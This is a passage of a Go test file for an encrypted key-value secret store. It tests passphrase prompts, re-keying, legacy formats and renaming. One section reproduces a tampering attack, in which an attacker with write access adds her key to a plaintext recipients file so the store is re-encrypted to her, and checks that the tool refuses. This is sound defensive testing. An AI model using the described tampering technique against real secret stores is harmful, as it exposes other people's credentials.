		t.Error("never asked for the passphrase")
	}
}

// Being asked twice for the same key in one command reads as a failure.
func TestKeyPassphraseIsAskedOnce(t *testing.T) {
	setupWithConfig(t)
	path := writeLockedSSHKey(t, t.TempDir(), "id_locked", "hunter2")
	asked := stubKeyPrompt(t, "hunter2", "hunter2", "hunter2")

	// set both reads the store and writes it back: two unlocks, one question.
	if _, err := runSet(context.Background(), cliReq(map[string]any{
		"key": "token", "value": "v", "identity": path,
	})); err != nil {
		t.Fatal(err)
	}
	if _, err := runSet(context.Background(), cliReq(map[string]any{
		"key": "other", "value": "v", "identity": path,
	})); err != nil {
		t.Fatal(err)
	}
	if *asked != 1 {
		t.Errorf("asked %d times, want 1", *asked)
	}
}

// A typo gets another go, not a wall.
func TestMistypedKeyPassphraseIsAskedAgain(t *testing.T) {
	setupWithConfig(t)
	path := writeLockedSSHKey(t, t.TempDir(), "id_locked", "right")
	asked := stubKeyPrompt(t, "wrong", "right")

	if _, err := runSet(context.Background(), cliReq(map[string]any{
		"key": "token", "value": "v", "identity": path,
	})); err != nil {
		t.Fatalf("second attempt should have worked: %v", err)
	}
	if *asked != 2 {
		t.Errorf("asked %d times, want 2", *asked)
	}
}

// There is one --passphrase and two things it could unlock. A store passphrase
// that does not fit the key is not a dead end: the prompt names the file, so
// which secret is wanted is never in doubt.
func TestKeyPassphraseIsAskedForEvenWhenAStorePassphraseWasGiven(t *testing.T) {
	setupWithConfig(t)
	path := writeLockedSSHKey(t, t.TempDir(), "id_locked", "the key one")
	asked := stubKeyPrompt(t, "the key one")

	if _, verr := parseIdentities(cliReq(map[string]any{"passphrase": "the store one"}), path); verr != nil {
		t.Fatalf("verr = %+v", verr)
	}
	if *asked != 1 {
		t.Errorf("asked %d times, want 1", *asked)
	}
}

// With nobody there to ask, a supplied passphrase that does not fit says so —
// "passphrase-protected" would send somebody looking for the one they gave.
func TestWrongKeyPassphraseIsNamedWhenNobodyCanBeAsked(t *testing.T) {
	setupWithConfig(t)
	path := writeLockedSSHKey(t, t.TempDir(), "id_locked", "right")
	asked := stubKeyPrompt(t, "right")

	req := plugin.NewRequest(map[string]any{"passphrase": "wrong"}, false, false).
		WithSurface(plugin.SurfaceMCP)
	_, verr := parseIdentities(req, path)
	if verr == nil || verr.Code != "kv.identity.locked" {
		t.Fatalf("verr = %+v", verr)
	}
	if !strings.Contains(verr.Error(), "wrong passphrase") {
		t.Errorf("message = %q", verr.Error())
	}
	if *asked != 0 {
		t.Error("an MCP request reached a terminal prompt")
	}
}

// A prompt fired by the tab key would hang a shell mid-command-line on a
// question nobody expects.
func TestCompletionNeverAsksForAKeyPassphrase(t *testing.T) {
	setupWithConfig(t)
	path := writeLockedSSHKey(t, t.TempDir(), "id_locked", "secret")
	asked := stubKeyPrompt(t, "secret")

	req := plugin.NewRequest(map[string]any{"identity": path}, false, false).
		WithSurface(plugin.SurfaceCompletion)
	if _, verr := parseIdentities(req, path); verr == nil {
		t.Error("completion unlocked a key")
	}
	if *asked != 0 {
		t.Errorf("completion asked %d questions", *asked)
	}
}

// An agent inheriting a locked key inherits nothing it can use, and saying
// "no key material here" would be the wrong answer to a different question.
func TestLockedIdentityIsReportedSeparately(t *testing.T) {
	_, configDir := setupWithConfig(t)
	path := writeLockedSSHKey(t, configDir, "kv.identity", "secret")
	stubKeyPrompt(t, "secret")

	if _, err := runSet(context.Background(), cliReq(map[string]any{"key": "k", "value": "v"})); err != nil {
		t.Fatalf("set with the default identity: %v", err)
	}
	if ok, _ := Unlockable(); ok {
		t.Error("a locked key counted as usable key material")
	}
	if got := LockedIdentity(); got != path {
		t.Errorf("LockedIdentity() = %q, want %q", got, path)
	}
	t.Setenv(passphraseEnv, "secret")
	if ok, _ := Unlockable(); !ok {
		t.Error("a locked key with its passphrase in the environment is usable")
	}
	if LockedIdentity() != "" {
		t.Error("still reported as locked with the passphrase available")
	}
}

// A regression test for a real bug review caught:
// Unlockable() trusted RTA_KV_IDENTITY without checking the path it names
// actually exists — unlike LockedIdentity(), its sibling two functions
// above, which already guarded this. `rta doctor` uses Unlockable() to tell
// an operator whether an MCP agent's inherited environment can decrypt the
// store unattended; a stale or typo'd env var used to report "yes" even
// though a real kv.get against the same environment would fail outright
// with kv.identity.unreadable.
func TestUnlockableDoesNotTrustAStaleIdentityEnvVar(t *testing.T) {
	_, configDir := setupWithConfig(t)
	path, _ := writeSSHKeypair(t, configDir, "id_ed25519")

	if _, err := runSet(context.Background(), cliReq(map[string]any{
		"key": "k", "value": "v", "identity": path,
	})); err != nil {
		t.Fatalf("set with an explicit identity: %v", err)
	}

	t.Setenv(identityEnv, filepath.Join(t.TempDir(), "does-not-exist"))
	if ok, source := Unlockable(); ok {
		t.Errorf("a nonexistent RTA_KV_IDENTITY counted as usable key material (source=%q)", source)
	}
}

// --- Re-keying -----------------------------------------------------------

// A regression test for a real bug review caught: saveTo
// writes the re-encrypted store and the plaintext kv.recipients file as two
// separate, non-atomic steps. If the second fails after the first
// succeeds, the store really is re-encrypted to the new key set, but the
// plaintext record of who can read it goes stale — and the error the
// operator sees has to say so explicitly, since `rta kv recipients` itself
// has no way to detect the mismatch on its own (it reads the plaintext
// file, not the ciphertext's embedded record).
func TestRekeyErrorNamesTheStaleRecipientsFileWhenOnlyThatWriteFails(t *testing.T) {
	dataDir := setup(t)

	id, err := generateX25519Identity()
	if err != nil {
		t.Fatal(err)
	}
	spec := id.Recipient().String()

	// saveTo never reads kv.recipients, only writes it — so preempting it as
	// a directory up front (rather than mid-call, which nothing here can do
	// to a single real filesystem) reproduces exactly the failure this test
	// is about: writeAtomic (kv.age, a different file) still succeeds, and
	// saveRecipients' own atomicfile.Write, whose final step renames onto
	// this exact path, cannot rename a file onto an existing directory.
	if err := os.Mkdir(filepath.Join(dataDir, "kv.recipients"), 0o755); err != nil {
		t.Fatal(err)
	}

	_, verr := saveTo(context.Background(), plugin.SurfaceCLI,
		store{Entries: map[string]entry{"k": {Value: []byte("v")}}},
		[]age.Recipient{id.Recipient()},
		[]string{spec},
	)
	if verr == nil {
		t.Fatal("expected the recipients write to fail")
	}
	if !strings.Contains(verr.Hint, "WAS re-encrypted") {
		t.Errorf("hint = %q, want it to say the store was re-encrypted despite the failure", verr.Hint)
	}

	// Prove the ciphertext half really did commit, independent of the
	// failed plaintext write: decrypt kv.age directly with the identity
	// saveTo was told to encrypt it to.
	data, err := os.ReadFile(storePath())
	if err != nil {
		t.Fatal(err)
	}
	r, err := age.Decrypt(bytes.NewReader(data), id)
	if err != nil {
		t.Fatalf("the store was not actually encrypted to the given recipient: %v", err)
	}
	plaintext, err := io.ReadAll(r)
	if err != nil {
		t.Fatal(err)
	}
	var s store
	if err := json.Unmarshal(plaintext, &s); err != nil {
		t.Fatal(err)
	}
	if string(s.Entries["k"].Value) != "v" {
		t.Errorf("decrypted entries = %+v", s.Entries)
	}
}

// "I want both": the store keeps opening with the SSH key it was locked to,
// and gains one that needs no passphrase and no flag.
func TestRekeyGenerateAddsAKeyWithoutDroppingTheOldOne(t *testing.T) {
	_, configDir := setupWithConfig(t)
	private, _ := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runInit, map[string]any{"identity": private}, false)
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t", "identity": private}, false)

	text(t, runRekey, map[string]any{"generate": true, "identity": private}, false)

	if specs, _ := loadRecipients(); len(specs) != 2 {
		t.Fatalf("recipients = %v, want both keys", specs)
	}
	// The SSH key still opens it…
	v, err := runGet(context.Background(), req(map[string]any{"key": "token", "identity": private}, false))
	if err != nil || v.(view.Text).Body != "s3cr3t" {
		t.Errorf("ssh key stopped working: %v %v", v, err)
	}
	// …and so does the generated one, which needs no flag at all.
	v, err = runGet(context.Background(), plugin.NewRequest(map[string]any{"key": "token"}, false, false))
	if err != nil || v.(view.Text).Body != "s3cr3t" {
		t.Errorf("generated key does not open it: %v %v", v, err)
	}
	if _, err := os.Stat(filepath.Join(configDir, "kv.identity")); err != nil {
		t.Errorf("no key generated: %v", err)
	}
}

// "I want to switch": --only makes the named set the whole set, so the key
// that used to open the store no longer does.
func TestRekeyOnlyGenerateSwitchesTheLock(t *testing.T) {
	setupWithConfig(t)
	private, _ := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runInit, map[string]any{"identity": private}, false)
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t", "identity": private}, false)

	body := text(t, runRekey, map[string]any{"generate": true, "only": true, "identity": private}, false)
	if !strings.Contains(body, "dropped") {
		t.Errorf("a dropped reader should be stated plainly: %q", body)
	}

	if specs, _ := loadRecipients(); len(specs) != 1 {
		t.Fatalf("recipients = %v, want only the new key", specs)
	}
	v, err := runGet(context.Background(), plugin.NewRequest(map[string]any{"key": "token"}, false, false))
	if err != nil || v.(view.Text).Body != "s3cr3t" {
		t.Fatalf("the new key does not open it: %v %v", v, err)
	}
	// The old key is out. (RTA_KV_IDENTITY is empty here, so naming it is the
	// only way it could still be tried.)
	_, err = runGet(context.Background(), req(map[string]any{"key": "token", "identity": private}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.wrongkey" {
		t.Errorf("the dropped key still opens the store: %+v", ve)
	}
}

// Naming the key you have is the obvious thing to try, and it is proof you
// have it — which is the question the lockout guard is really asking.
func TestRekeyAcceptsThePrivateKeyYouHave(t *testing.T) {
	setupWithConfig(t)
	private, _ := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t"}, false)

	// No --identity: the private key names itself as the surviving reader.
	text(t, runRekey, map[string]any{"only": true, "recipient": []string{private}}, false)

	specs, _ := loadRecipients()
	if len(specs) != 1 || strings.HasPrefix(specs[0], "-----BEGIN") {
		t.Fatalf("recorded %v — only the public half may be recorded", specs)
	}
	v, err := runGet(context.Background(), req(map[string]any{"key": "token", "identity": private}, false))
	if err != nil || v.(view.Text).Body != "s3cr3t" {
		t.Errorf("the named key does not open it: %v %v", v, err)
	}
}

// Re-keying starts by proving you can read what you are about to re-encrypt.
func TestRekeyRefusesAStoreItCannotOpen(t *testing.T) {
	setupWithConfig(t)
	private, _ := writeSSHKeypair(t, t.TempDir(), "mine")
	theirs, _ := writeSSHKeypair(t, t.TempDir(), "theirs")
	text(t, runInit, map[string]any{"identity": private}, false)
	text(t, runSet, map[string]any{"key": "k", "value": "v", "identity": private}, false)

	_, err := runRekey(context.Background(), req(map[string]any{"generate": true, "identity": theirs}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.wrongkey" {
		t.Fatalf("err = %+v, want a refusal to re-key what it cannot read", ve)
	}
	// And nothing was generated on the way to failing.
	if fileExists(defaultIdentity()) {
		t.Error("a key was generated for a re-key that could not happen")
	}
}

// --dry-run has to be worth trusting: it must not leave a key behind.
func TestRekeyDryRunGeneratesNothing(t *testing.T) {
	setupWithConfig(t)
	text(t, runSet, map[string]any{"key": "k", "value": "v"}, false)

	body := text(t, runRekey, map[string]any{"generate": true, "only": true}, true)
	if !strings.Contains(body, "would") {
		t.Errorf("preview = %q", body)
	}
	if fileExists(defaultIdentity()) {
		t.Error("--dry-run generated a key")
	}
	if specs, _ := loadRecipients(); len(specs) != 0 {
		t.Errorf("--dry-run changed the lock: %v", specs)
	}
}

// --- kv.recipients cannot rewrite who can read the store ------------------
//
// kv.recipients has to be plaintext, readable without unlocking anything —
// which also makes it a file with no cryptographic tie to the store at all,
// editable by anyone who can write to the data directory without ever
// holding a key. An ordinary write used to trust it completely: whatever it
// said, that is who the whole store got re-encrypted to. Tampering with it
// by hand, with zero decryption capability, was a complete route to reading
// every secret in the store — the moment anyone made an unrelated write.

// The exact attack: no key, no decrypt — just a plaintext file edit, and an
// ordinary write that has nothing to do with it.
func TestATamperedRecipientsFileCannotWidenReadersOnAnOrdinaryWrite(t *testing.T) {
	_, configDir := setupWithConfig(t)
	victim, victimPub := writeSSHKeypair(t, t.TempDir(), "victim")
	_, malloryPub := writeSSHKeypair(t, t.TempDir(), "mallory")

	text(t, runInit, map[string]any{"identity": victim}, false)
	text(t, runSet, map[string]any{"key": "prod-token", "value": "super-secret", "identity": victim}, false)

	// Mallory never touches a key or the ciphertext — only the plaintext
	// file beside it.
	specs, verr := loadRecipients()
	if verr != nil || len(specs) != 1 {
		t.Fatalf("recipients = %v (%v)", specs, verr)
	}
	pub, err := os.ReadFile(malloryPub)
	if err != nil {
		t.Fatal(err)
	}
	if verr := saveRecipients(append(specs, strings.TrimSpace(string(pub)))); verr != nil {
		t.Fatal(verr)
	}

	// An ordinary, unrelated write: nothing about this call mentions
	// recipients, prod-token, or Mallory.
	_, err = runSet(context.Background(), req(map[string]any{
		"key": "unrelated", "value": "v", "identity": victim,
	}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.recipients.mismatch" || ve.Hint == "" {
		t.Fatalf("the tampered file was trusted instead of refused: %+v", ve)
	}

	// Mallory still cannot read anything — the refusal actually stopped the
	// re-encryption, not just the message.
	_, err = runGet(context.Background(), req(map[string]any{"key": "prod-token", "identity": victim}, false))
	if err != nil {
		t.Fatalf("the legitimate owner lost access after a refused write: %v", err)
	}
	_ = configDir
	_ = victimPub
}

// The suggested reconciliation actually reconciles: it clears the mismatch
// and restores ordinary writes, and it is the operator's own explicit,
// confirmed action — not something that happens on their behalf.
func TestRecipientsMismatchIsResolvedByRekey(t *testing.T) {
	setupWithConfig(t)
	victim, victimPub := writeSSHKeypair(t, t.TempDir(), "victim")
	_, malloryPub := writeSSHKeypair(t, t.TempDir(), "mallory")
	text(t, runInit, map[string]any{"identity": victim}, false)
	text(t, runSet, map[string]any{"key": "k", "value": "v", "identity": victim}, false)

	specs, _ := loadRecipients()
	pub, _ := os.ReadFile(malloryPub)
	if verr := saveRecipients(append(specs, strings.TrimSpace(string(pub)))); verr != nil {
		t.Fatal(verr)
	}

	text(t, runRekey, map[string]any{"only": true, "recipient": []string{victimPub}, "identity": victim}, false)

	if _, err := runSet(context.Background(), req(map[string]any{
		"key": "again", "value": "v", "identity": victim,
	}, false)); err != nil {
		t.Fatalf("an ordinary write after reconciling should work: %v", err)
	}
}

// A store of keys written before there was a record inside has nothing that vouches for the
// list beside it, and anyone who can write the directory can add a key to that. So the list
// is not taken for the readers: whoever holds a key names them once, which starts the record.
func TestAStoreWithNoRecordDoesNotBelieveTheList(t *testing.T) {
	setupWithConfig(t)
	victim, _ := writeSSHKeypair(t, t.TempDir(), "victim")
	text(t, runInit, map[string]any{"identity": victim}, false)
	with := func(values map[string]any) plugin.Request {
		values["identity"] = victim
		return req(values, false)
	}

	// The shape of an older store: the record a write leaves is taken out.
	s, verr := load(context.Background(), with(map[string]any{}))
	if verr != nil {
		t.Fatal(verr)
	}
	recipients, _, _, verr := writeKeys(with(map[string]any{}), s)
	if verr != nil {
		t.Fatal(verr)
	}
	s.Recipients = nil
	if _, verr := saveTo(context.Background(), plugin.SurfaceCLI, s, recipients, nil); verr != nil {
		t.Fatal(verr)
	}

	_, other := ageKey(t, t.TempDir(), "other")
	for name, run := range map[string]func() error{
		"set": func() error {
			_, err := runSet(context.Background(), with(map[string]any{"key": "k", "value": "v"}))
			return err
		},
		"rekey that adds": func() error {
			_, err := runRekey(context.Background(), with(map[string]any{"recipient": []string{other}}))
			return err
		},
	} {
		if ve := view.AsError(run(), "z"); ve.Code != "kv.recipients.mismatch" || !strings.Contains(ve.Message, "no record") {
			t.Errorf("%s: %+v, want it refused for want of a record", name, ve)
		}
	}
	if _, err := runRekey(context.Background(), with(map[string]any{"only": true, "recipient": []string{victim}})); err != nil {
		t.Fatalf("naming the readers outright: %v", err)
	}
	if _, err := runSet(context.Background(), with(map[string]any{"key": "k", "value": "v"})); err != nil {
		t.Errorf("a write once there is a record: %v", err)
	}
}

// A passphrase store is a store like any other: it re-keys to a key you hold.
func TestRekeyMovesAPassphraseStoreToAKey(t *testing.T) {
	setupWithConfig(t)
	private, _ := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t"}, false)

	text(t, runRekey, map[string]any{"only": true, "recipient": []string{private + ".pub"}, "identity": private}, false)

	if _, err := runList(context.Background(), req(nil, false)); err == nil {
		t.Error("the passphrase still opens it")
	}
	v, err := runGet(context.Background(), req(map[string]any{"key": "token", "identity": private}, false))
	if err != nil || v.(view.Text).Body != "s3cr3t" {
		t.Errorf("the key does not open it: %v %v", v, err)
	}
}

// kv.recipients decides key-vs-passphrase mode, and it is exactly as
// writable as everything else in the data directory: by anyone who can
// write there without ever holding a key or a passphrase. Appending even
// one garbage line to it must not lock the legitimate passphrase holder
// out of a store that is, underneath, unchanged and still
// passphrase-encrypted — and must not block the one documented recovery
// path either.
func TestGarbageInRecipientsDoesNotLockOutTheRealPassphrase(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t"}, false)

	f, err := os.OpenFile(recipientsPath(), os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := f.WriteString("garbage-not-a-real-recipient\n"); err != nil {
		t.Fatal(err)
	}
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}

	v, err := runGet(context.Background(), req(map[string]any{"key": "token"}, false))
	if err != nil {
		t.Fatalf("the correct passphrase was refused after garbage landed in kv.recipients: %v", err)
	}
	if v.(view.Text).Body != "s3cr3t" {
		t.Fatalf("got %v", v)
	}

	// The documented recovery path must not be blocked by the same check.
	if _, err := runRekey(context.Background(), req(map[string]any{
		"only": true, "generate": true,
	}, false)); err != nil {
		t.Fatalf("kv rekey, the documented recovery, was itself blocked: %v", err)
	}
}

// Writing an entry must never change who can read the store — that is the
// whole reason `kv set` is a write and `kv rekey` is destructive.
func TestSetCannotChangeTheLock(t *testing.T) {
	setupWithConfig(t)
	private, _ := writeSSHKeypair(t, t.TempDir(), "id_ed25519")
	text(t, runSet, map[string]any{"key": "k", "value": "v"}, false)

	_, err := runSet(context.Background(), req(map[string]any{
		"key": "k2", "value": "v2", "identity": private,
	}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.identity.wrongmode" || !strings.Contains(ve.Hint, "rekey") {
		t.Fatalf("err = %+v, want the flag to be refused rather than ignored", ve)
	}
	if specs, _ := loadRecipients(); len(specs) != 0 {
		t.Errorf("a write changed the recipients: %v", specs)
	}
}

// A passphrase-protected SSH key is where people reach for ssh-agent, which
// cannot help — the refusal has to say so rather than let them try.
func TestLockedKeyExplainsThatTheAgentCannotHelp(t *testing.T) {
	setupWithConfig(t)
	path := writeLockedSSHKey(t, t.TempDir(), "id_locked", "hunter2")
	_, verr := parseIdentities(plugin.NewRequest(nil, false, false), path)
	if verr == nil || verr.Code != "kv.identity.locked" {
		t.Fatalf("verr = %+v", verr)
	}
	if !strings.Contains(verr.Hint, "ssh-agent") {
		t.Errorf("hint does not mention the agent: %q", verr.Hint)
	}
	// The key that needs no passphrase is made by kv.init only while there is
	// no store: once there is one, kv.init refuses it and kv.rekey adds one.
	if !strings.Contains(verr.Hint, "`rta kv init --generate` makes one") {
		t.Errorf("before a store, hint = %q, want kv.init", verr.Hint)
	}
	if err := os.WriteFile(storePath(), []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	_, verr = parseIdentities(plugin.NewRequest(nil, false, false), path)
	if verr == nil || !strings.Contains(verr.Hint, "`rta kv rekey --generate`, once this one has opened the store") {
		t.Errorf("with a store, hint = %+v, want kv.rekey", verr)
	}
}

// kv.status is the cheap question and stays one: it reads the file and the
// recipients, so it answers about a store nothing here could open — and about
// one that is not an age file at all, which only a decrypt would find out. What
// is inside is kv.overview's.
func TestStatusAnswersWithoutOpeningTheStore(t *testing.T) {
	setup(t)
	if err := os.WriteFile(storePath(), []byte("this is not an age file"), 0o600); err != nil {
		t.Fatal(err)
	}

	v, err := runStatus(t.Context(), req(nil, false))
	if err != nil {
		t.Fatalf("status of a store nothing can open: %v", err)
	}
	kv, ok := v.(view.KeyValue)
	if !ok {
		t.Fatalf("status = %s, want a KeyValue", view.TypeOf(v))
	}
	for _, want := range []string{"store", "size", "changed", "locked with", "unlocks here"} {
		if pairValue(kv, want) == "" {
			t.Errorf("status has no %q line: %v", want, kv.Pairs)
		}
	}
}

// The detail page moved to kv.overview, with the inventory it composed from
// kv.list: status declares none, so a caller that still asks for one — a script
// written for the flag — gets the same short answer rather than a page.
func TestStatusHasNoDetailPage(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "db-password", "value": "s3cr3t"}, false)

	for _, c := range Plugin().Capabilities {
		if c.ID == "kv.status" && c.Detailed {
			t.Error("kv.status still declares a detail page")
		}
	}
	v, err := runStatus(t.Context(), req(map[string]any{"detail": true}, false))
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := v.(view.KeyValue); !ok {
		t.Errorf("status with detail = %s, want the same KeyValue", view.TypeOf(v))
	}
}

// Every store written before entry.Value became []byte encodes its values as
// plain JSON strings. Reading one as base64 fails outright — which is how an
// upgrade turned a working store into "illegal base64 data at input byte 0"
// and locked every secret in it behind a parse error.
func TestLegacyStoreValuesAreStillReadable(t *testing.T) {
	legacy := []byte(`{"entries":{
		"db-password":{"value":"hunter2","description":"staging","kind":"string",
			"created":"2026-01-02T03:04:05Z","updated":"2026-01-02T03:04:05Z"},
		"binary-ish":{"value":"not/valid/base64!!","kind":"string",
			"created":"2026-01-02T03:04:05Z","updated":"2026-01-02T03:04:05Z"}
	}}`)
	s, verr := decodeStore(legacy)
	if verr != nil {
		t.Fatalf("a legacy store must still open: %v", verr)
	}
	if got := string(s.Entries["db-password"].Value); got != "hunter2" {
		t.Errorf("value = %q, want the original string", got)
	}
	if got := string(s.Entries["binary-ish"].Value); got != "not/valid/base64!!" {
		t.Errorf("value = %q", got)
	}
	if got := s.Entries["db-password"].Description; got != "staging" {
		t.Errorf("legacy metadata was dropped: description = %q", got)
	}
	if s.Entries["db-password"].Created.IsZero() {
		t.Error("legacy timestamps were dropped")
	}
}

// The current format must keep winning: base64 values are decoded as bytes,
// not handed back as the base64 text that encodes them.
func TestCurrentStoreStillDecodesAsBytes(t *testing.T) {
	current := []byte(`{"version":2,"entries":{"k":{"value":"aHVudGVyMg==",` +
		`"created":"2026-01-02T03:04:05Z","updated":"2026-01-02T03:04:05Z"}}}`)
	s, verr := decodeStore(current)
	if verr != nil {
		t.Fatal(verr)
	}
	if got := string(s.Entries["k"].Value); got != "hunter2" {
		t.Errorf("value = %q, want the decoded bytes", got)
	}
}

func TestGarbageIsStillACorruptStore(t *testing.T) {
	if _, verr := decodeStore([]byte("this is not JSON at all")); verr == nil {
		t.Fatal("garbage must not parse as either format")
	} else if verr.Code != "kv.store.corrupt" {
		t.Errorf("code = %q", verr.Code)
	}
}

// Reading a legacy store is a guess made once: the write that follows stamps
// the format, so the guess never has to be made about this store again. A
// value that survives that round trip byte for byte is the proof.
func TestALegacyStoreIsStampedOnTheNextWrite(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "k", "value": "hunter2"}, false)

	s, verr := load(context.Background(), req(nil, false))
	if verr != nil {
		t.Fatal(verr)
	}
	if s.Version != storeVersion {
		t.Errorf("version = %d, want %d", s.Version, storeVersion)
	}
	if got := string(s.Entries["k"].Value); got != "hunter2" {
		t.Errorf("value = %q", got)
	}
}

// --- Renaming, filtering, counting ------------------------------------------

// Renaming used to be `kv get` piped into `kv set` and then `kv rm`: two
// grants, and the secret itself sitting in shell history at the join. The
// entry moves inside the store instead, and everything that is not its name
// travels with it.
func TestRenameKeepsTheValueAndEverythingKnownAboutIt(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{
		"key": "old-token", "value": "s3cr3t", "description": "staging API",
	}, false)
	before := storedEntry(t, "old-token")

	body := text(t, runRename, map[string]any{"key": "old-token", "new-name": "staging-token"}, false)

	if got := text(t, runGet, map[string]any{"key": "staging-token"}, false); got != "s3cr3t" {
		t.Errorf("value under the new name = %q", got)
	}
	if _, err := runGet(context.Background(), req(map[string]any{"key": "old-token"}, false)); err == nil {
		t.Error("the old name still resolves")
	}
	after := storedEntry(t, "staging-token")
	if after.Description != "staging API" {
		t.Errorf("description = %q", after.Description)
	}
	// A name is not a rotation. `kv list`'s Updated column is the one place a
	// token that has been sitting there for fourteen months is visible, and a
	// rename that reset it would answer "just now" to the only question that
	// column exists to answer.
	if !after.Updated.Equal(before.Updated) || !after.Created.Equal(before.Created) {
		t.Errorf("timestamps moved: %v/%v, want %v/%v",
			after.Created, after.Updated, before.Created, before.Updated)
	}
	if strings.Contains(body, "s3cr3t") {
		t.Errorf("the confirmation printed the value: %q", body)
	}
}

// Renaming onto an existing key would destroy the secret in it with no
// history and no undo — kv.rm's question — and a grant scoped to the key
// being renamed says nothing at all about the one being clobbered.
func TestRenameRefusesToClobberAnExistingKey(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "staging", "value": "staging-secret"}, false)
	text(t, runSet, map[string]any{"key": "prod", "value": "prod-secret"}, false)

	_, err := runRename(context.Background(), req(map[string]any{"key": "staging", "new-name": "prod"}, false))
	ve := view.AsError(err, "z")
	if ve.Code != "kv.rename.taken" {
		t.Fatalf("clobbering rename = %+v", ve)
	}
	if !strings.Contains(ve.Hint, "kv rm") {
		t.Errorf("hint does not name the command that does ask: %q", ve.Hint)
	}
	if got := text(t, runGet, map[string]any{"key": "prod"}, false); got != "prod-secret" {
		t.Fatalf("the target secret was destroyed: %q", got)
	}
	if got := text(t, runGet, map[string]any{"key": "staging"}, false); got != "staging-secret" {
		t.Errorf("the source was moved anyway: %q", got)
	}
}

func TestRenameDryRunMovesNothing(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "old", "value": "s3cr3t"}, false)

	body := text(t, runRename, map[string]any{"key": "old", "new-name": "new"}, true)

	if !strings.HasPrefix(body, "would rename") {
		t.Errorf("dry run = %q", body)
	}
	if got := text(t, runGet, map[string]any{"key": "old"}, false); got != "s3cr3t" {
		t.Errorf("a dry run moved the entry: %q", got)
	}
	if _, err := runGet(context.Background(), req(map[string]any{"key": "new"}, false)); err == nil {
		t.Error("a dry run created the new name")
	}
}

func TestRenameToTheSameNameIsCoded(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "token", "value": "s3cr3t"}, false)
	_, err := runRename(context.Background(), req(map[string]any{"key": "token", "new-name": "token"}, false))
	if ve := view.AsError(err, "z"); ve.Code != "kv.rename.samename" {
		t.Errorf("rename onto itself = %+v", ve)
	}
}

// The name is the half you have forgotten. "Which one was the deploy key for
// the staging cluster" is answerable from what you wrote down at the time and
// not from `ci-2`, so the description is searched too — and never printed as
// anything but the description, which kv.list already shows.
func TestListMatchesDescriptionsAsWellAsNames(t *testing.T) {
	setup(t)
	text(t, runSet, map[string]any{"key": "ci-2", "value": "v", "description": "AWS deploy key, staging"}, false)
	text(t, runSet, map[string]any{"key": "aws-root", "value": "v", "description": "billing only"}, false)
	text(t, runSet, map[string]any{"key": "gh-token", "value": "v"}, false)

	tbl := table(t, runList, map[string]any{"match": "AWS"})
	if len(tbl.Rows) != 2 {
		t.Fatalf("match aws = %v, want the name and the description hit", tbl.Rows)
	}
	// Case-insensitive: nobody remembers whether they wrote AWS or aws.
	if tbl.Rows[0][col(t, tbl, "Key")] != "aws-root" || tbl.Rows[1][col(t, tbl, "Key")] != "ci-2" {
		t.Errorf("match aws = %v", tbl.Rows)
	}
	if len(table(t, runList, map[string]any{"match": "staging", "kind": "string"}).Rows) != 1 {
		t.Error("--match and --kind do not narrow together")
	}
}

// "No keys stored yet — add one with…" sent people off to re-add a secret
// that was there all along, one filter away.
func TestAnEmptyListSaysWhichKindOfEmptyItIs(t *testing.T) {
	setup(t)
	if got := emptyList(plugin.SurfaceCLI, 0, 0, "", "", ""); !strings.Contains(got, "No keys stored yet") {
		t.Errorf("empty store = %q", got)
	}
	got := emptyList(plugin.SurfaceCLI, 4, 2, "", "json", "aws")
	for _, want := range []string{"of kind json", `matching "aws"`, "holds 4 keys"} {
		if !strings.Contains(got, want) {
			t.Errorf("filtered empty = %q, want it to mention %q", got, want)
		}
	}
	if got := emptyList(plugin.SurfaceCLI, 1, 0, "", "json", ""); !strings.Contains(got, "holds 1 key") {
		t.Errorf("one stored key = %q", got)
	}
}

// "locked to 1 key(s)" is the shape of message that gets written once and
// read every day. A store whose status line cannot count is not the thing to
// look careless about.
func TestNothingCountsWithParenthesisedPlurals(t *testing.T) {
	setupWithConfig(t)
	text(t, runInit, map[string]any{"generate": true}, false)

	v, err := runStatus(context.Background(), plugin.NewRequest(nil, false, false))
	if err != nil {
		t.Fatal(err)
	}
	if got := pairValue(v.(view.KeyValue), "locked to"); !strings.HasPrefix(got, "1 key —") {
		t.Errorf("locked to = %q", got)
	}
	if got := format.CountOf(2, "reader"); got != "2 readers" {
		t.Errorf("format.CountOf(2, reader) = %q", got)
	}
	// The -y rule, the only one that comes up.
	if got := format.CountOf(2, "identity"); got != "2 identities" {
		t.Errorf("format.CountOf(2, identity) = %q", got)
	}
}

// A folder is what names share, not a thing that is stored. The grant
// vocabulary rests on that: a scope ending in "/" covers the records under it,
// so a *record* by that name would be covered exactly and as a prefix at once,
// and no reader could tell which a grant meant.
func TestAKeyCannotBeNamedLikeAFolder(t *testing.T) {
	for _, key := range []string{"prod/", "prod/eu/", "/"} {
		if verr := checkKeyName(key); verr == nil {
			t.Errorf("%q was accepted as an entry name", key)
		} else if verr.Code != "kv.set.foldername" {
			t.Errorf("%q refused as %s, want kv.set.foldername", key, verr.Code)
		}
	}
	// And the folder convention itself stays free: these are ordinary names.
	for _, key := range []string{"prod/db-password", "prod/eu/db-password", "db-password", "prod"} {
		if verr := checkKeyName(key); verr != nil {
